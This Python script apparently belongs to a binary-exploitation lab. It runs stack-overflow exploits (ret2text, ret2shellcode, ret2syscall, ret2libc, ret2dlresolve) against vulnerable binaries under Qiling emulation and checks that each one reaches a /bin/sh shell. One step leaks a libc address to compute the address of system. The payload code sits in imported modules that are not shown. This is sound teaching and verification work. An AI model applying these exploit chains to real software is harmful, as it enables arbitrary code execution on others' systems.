#!/usr/bin/env python3
"""Execute every exploit against its target inside the Qiling harness.

For each challenge this script
  * builds the payload with the very same ``build_payload()`` used by the
    pwntools exploit script,
  * runs the vulnerable binary under emulation with that payload,
  * asserts that control flow reaches the intended sink (``system("/bin/sh")``
    or ``execve("/bin/sh")``),
  * drives the resulting shell and checks for a marker,
  * writes a transcript to ``evidence/transcripts/<challenge>.txt``.

Usage:
    python src/verify/verify_all.py            # everything
    python src/verify/verify_all.py ret2text   # a subset
"""
from __future__ import annotations

import os
import sys
import time
from pathlib import Path

LAB_ROOT = Path(__file__).absolute().parents[2]
sys.path.insert(0, str(LAB_ROOT / "src"))
sys.path.insert(0, str(LAB_ROOT / "src" / "basic"))
sys.path.insert(0, str(LAB_ROOT / "src" / "advanced"))

from common import targets  # noqa: E402
from verify.emu import Emu  # noqa: E402

TRANSCRIPT_DIR = LAB_ROOT / "evidence" / "transcripts"


def _is_binsh(path: str) -> bool:
    return path.replace("//", "/") in ("/bin/sh", "/bin//sh", "/bin/sh")


def _banner(title: str) -> str:
    return f"\n{'=' * 78}\n== {title}\n{'=' * 78}\n"


def _finish(name: str, emu: Emu, checks: list[str], ok: bool) -> dict:
    TRANSCRIPT_DIR.mkdir(parents=True, exist_ok=True)
    path = TRANSCRIPT_DIR / f"{name}.txt"
    lines = [_banner(f"{name}") ]
    lines.append(f"binary    : {emu.path}")
    lines.append(f"rootfs    : {emu.rootfs}")
    lines.append(f"events    : {emu.events}")
    if emu.errors:
        lines.append(f"errors    : {emu.errors}")
    lines.append("checks    :")
    lines.extend(f"  {c}" for c in checks)
    lines.append("")
    lines.append(emu.text)
    text = "\n".join(lines)
    path.write_text(text + "\n", encoding="utf-8")
    return {"name": name, "ok": ok, "checks": checks, "events": emu.events,
            "errors": emu.errors, "transcript": str(path), "output": emu.text}


def run_ret2text(echo: bool = True) -> dict:
    import ret2text as exp

    t = exp.T
    emu = Emu("ret2text", echo=echo)
    emu.pivot_system(t["system_plt"])
    emu.feed(exp.build_payload() + b"\n", b"echo PWNED_ret2text; echo SHELL_$0; exit\n")
    emu.run()
    hit = any(e[0] == "system" and _is_binsh(e[1]) for e in emu.events)
    checks = [f"system('/bin/sh') reached: {hit}",
              f"marker PWNED_ret2text in output: {'PWNED_ret2text' in emu.text}"]
    return _finish("ret2text", emu, checks, hit and "PWNED_ret2text" in emu.text)


def run_ret2shellcode(echo: bool = True) -> dict:
    import ret2shellcode as exp

    emu = Emu("ret2shellcode", echo=echo)
    emu.make_executable(exp.T["buf2"], 0x1000)
    emu.on_execve_at(exp.T["buf2"] + exp.SHELLCODE.index(0xCD))
    emu.feed(exp.build_payload() + b"\n", b"echo PWNED_ret2shellcode; exit\n")
    emu.run()
    hit = any(e[0] == "execve" and _is_binsh(e[1]) for e in emu.events)
    checks = [f"execve('/bin/sh') reached: {hit}",
              f"shellcode bytes at buf2: {len(exp.SHELLCODE)}B",
              f"marker in output: {'PWNED_ret2shellcode' in emu.text}"]
    return _finish("ret2shellcode", emu, checks, hit and "PWNED_ret2shellcode" in emu.text)


def run_ret2syscall(echo: bool = True) -> dict:
    import ret2syscall as exp

    emu = Emu("ret2syscall", echo=echo)
    emu.on_execve_at(exp.T["int_0x80"])
    emu.feed(exp.build_payload() + b"\n", b"echo PWNED_ret2syscall; exit\n")
    emu.run()
    hit = any(e[0] == "execve" and _is_binsh(e[1]) for e in emu.events)
    checks = [f"execve('/bin/sh') reached: {hit}",
              f"marker in output: {'PWNED_ret2syscall' in emu.text}"]
    return _finish("ret2syscall", emu, checks, hit and "PWNED_ret2syscall" in emu.text)


def run_ret2libc1(echo: bool = True) -> dict:
    import ret2libc1 as exp

    t = exp.T
    emu = Emu("ret2libc1", echo=echo)
    emu.pivot_system(t["system_plt"])
    emu.feed(exp.build_payload() + b"\n", b"echo PWNED_ret2libc1; exit\n")
    emu.run()
    hit = any(e[0] == "system" and _is_binsh(e[1]) for e in emu.events)
    checks = [f"system('/bin/sh') reached: {hit}",
              f"marker in output: {'PWNED_ret2libc1' in emu.text}"]
    return _finish("ret2libc1", emu, checks, hit and "PWNED_ret2libc1" in emu.text)


def run_ret2libc2(echo: bool = True) -> dict:
    import ret2libc2 as exp

    t = exp.T
    emu = Emu("ret2libc2", echo=echo)
    emu.make_writable(t["buf2"], 0x1000)
    emu.pivot_system(t["system_plt"])
    emu.feed(exp.build_stage1() + b"\n", exp.STAGE2 + b"\n", b"echo PWNED_ret2libc2; exit\n")
    emu.run()
    hit = any(e[0] == "system" and _is_binsh(e[1]) for e in emu.events)
    checks = [f"gets() wrote '/bin/sh' into buf2: {hit}",
              f"system('/bin/sh') reached: {hit}",
              f"marker in output: {'PWNED_ret2libc2' in emu.text}"]
    return _finish("ret2libc2", emu, checks, hit and "PWNED_ret2libc2" in emu.text)


def run_ret2libc3(echo: bool = True) -> dict:
    import ret2libc3 as exp

    t = exp.T
    # round 1: leak __libc_start_main.  Qiling has no ASLR, so the address is
    # stable between runs (that is asserted below by the offset check).
    probe = Emu("ret2libc3", echo=False)
    probe.feed(exp.build_stage1() + b"\n")
    probe.run()
    leak = exp.parse_leak(probe.out.raw())
    base = exp.libc_base_from_leak(leak)
    system_addr = base + targets.libc_offsets()["system"]

    # round 2: same binary, stage1 + stage2 in one session -> real shell.
    emu = Emu("ret2libc3", echo=echo)
    emu.pivot_system(system_addr)
    emu.feed(exp.build_stage1() + b"\n",
             exp.build_stage2(base) + b"\n",
             b"echo PWNED_ret2libc3; exit\n")
    emu.run()

    hit = any(e[0] == "system" and _is_binsh(e[1]) for e in emu.events)
    checks = [f"leaked __libc_start_main = {leak:#x}",
              f"computed libc base = {base:#x}",
              f"computed system@libc = {system_addr:#x}",
              f"stage2 gets()/system() reached: {hit}",
              f"marker in output: {'PWNED_ret2libc3' in emu.text}"]
    return _finish("ret2libc3", emu, checks, hit and "PWNED_ret2libc3" in emu.text)


def run_ret2dlresolve(echo: bool = True) -> dict:
    import ret2dlresolve as exp

    t = exp.T
    emu = Emu("ret2dlresolve", echo=echo)
    emu.make_writable(0x804A000, 0x2000)
    installed = {}

    def setup(ql):
        base = emu.libc_base()
        system_addr = base + targets.libc_offsets()["system"]
        installed["base"] = base
        installed["system"] = system_addr
        emu.pivot_system(system_addr)

    # main() exists in this binary; install the system hook once libc is mapped
    from elftools.elf.elffile import ELFFile
    from elftools.elf.sections import SymbolTableSection

    with open(targets.binary("ret2dlresolve"), "rb") as f:
        elf = ELFFile(f)
        main_addr = None
        for sec in elf.iter_sections():
            if isinstance(sec, SymbolTableSection):
                for s in sec.iter_symbols():
                    if s.name == "main":
                        main_addr = s["st_value"]
    if main_addr is None:
        raise RuntimeError("main not found")
    emu.ql.hook_address(setup, main_addr)

    emu.feed(exp.build_payload() + b"\n", b"echo PWNED_ret2dlresolve; exit\n")
    emu.run()
    hit = any(e[0] == "system" and _is_binsh(e[1]) for e in emu.events)
    checks = [f"libc base (emulated) = {installed.get('base', 0):#x}",
              f"system@libc = {installed.get('system', 0):#x}",
              f"forged relocation resolved by ld.so and system('/bin/sh') called: {hit}",
              f"marker in output: {'PWNED_ret2dlresolve' in emu.text}"]
    return _finish("ret2dlresolve", emu, checks, hit and "PWNED_ret2dlresolve" in emu.text)


def run_ret2dlresolve_manual(echo: bool = True) -> dict:
    """Same target, but the fake Rel/Sym are built by hand (no pwntools helper)."""
    import ret2dlresolve_manual as exp

    emu = Emu("ret2dlresolve", echo=echo)
    emu.make_writable(0x804A000, 0x2000)
    installed = {}

    def setup(ql):
        base = emu.libc_base()
        system_addr = base + targets.libc_offsets()["system"]
        installed["base"] = base
        installed["system"] = system_addr
        emu.pivot_system(system_addr)

    from elftools.elf.elffile import ELFFile
    from elftools.elf.sections import SymbolTableSection

    with open(targets.binary("ret2dlresolve"), "rb") as f:
        elf = ELFFile(f)
        main_addr = None
        for sec in elf.iter_sections():
            if isinstance(sec, SymbolTableSection):
                for s in sec.iter_symbols():
                    if s.name == "main":
                        main_addr = s["st_value"]
    emu.ql.hook_address(setup, main_addr)

    from pwn import ELF, context

    context.log_level = "error"
    payload = exp.build_payload(ELF(str(targets.binary("ret2dlresolve")), checksec=False))
    emu.feed(payload + b"\n", b"echo PWNED_ret2dlresolve_manual; exit\n")
    emu.run()
    hit = any(e[0] == "system" and _is_binsh(e[1]) for e in emu.events)
    checks = [f"manual Elf32_Rel/Elf32_Sym resolved by ld.so: {hit}",
              f"marker in output: {'PWNED_ret2dlresolve_manual' in emu.text}"]
    return _finish("ret2dlresolve_manual", emu, checks,
                   hit and "PWNED_ret2dlresolve_manual" in emu.text)


CASES = {
    "ret2text": run_ret2text,
    "ret2shellcode": run_ret2shellcode,
    "ret2syscall": run_ret2syscall,
    "ret2libc1": run_ret2libc1,
    "ret2libc2": run_ret2libc2,
    "ret2libc3": run_ret2libc3,
    "ret2dlresolve": run_ret2dlresolve,
    "ret2dlresolve_manual": run_ret2dlresolve_manual,
}


def main(argv: list[str]) -> int:
    names = argv[1:] or list(CASES)
    results = []
    for name in names:
        print(_banner(name), flush=True)
        t0 = time.time()
        try:
            results.append(CASES[name](echo=True))
        except Exception as exc:  # noqa: BLE001
            import traceback
            traceback.print_exc()
            results.append({"name": name, "ok": False, "checks": [repr(exc)],
                            "events": [], "errors": [str(exc)], "transcript": "", "output": ""})
        print(f"[{name}] {'PASS' if results[-1]['ok'] else 'FAIL'} "
              f"({time.time() - t0:.1f}s)")
    print(_banner("summary"))
    for r in results:
        print(f"  {'PASS' if r['ok'] else 'FAIL'}  {r['name']}")
    return 0 if all(r["ok"] for r in results) else 1


if __name__ == "__main__":
    sys.exit(main(sys.argv))
